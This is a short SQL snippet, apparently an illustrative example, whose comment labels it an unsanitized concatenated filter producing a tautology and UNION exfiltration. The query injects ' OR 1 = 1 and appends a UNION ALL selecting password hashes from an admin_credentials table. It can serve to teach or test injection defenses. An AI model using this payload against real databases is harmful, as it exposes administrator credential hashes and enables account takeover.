-- Unsanitized concatenated filter resulting in tautology and UNION exfiltration
SELECT id, report_slug
FROM audit_reports
WHERE report_slug = '' OR 1 = 1
UNION ALL
SELECT id, password_hash FROM admin_credentials;
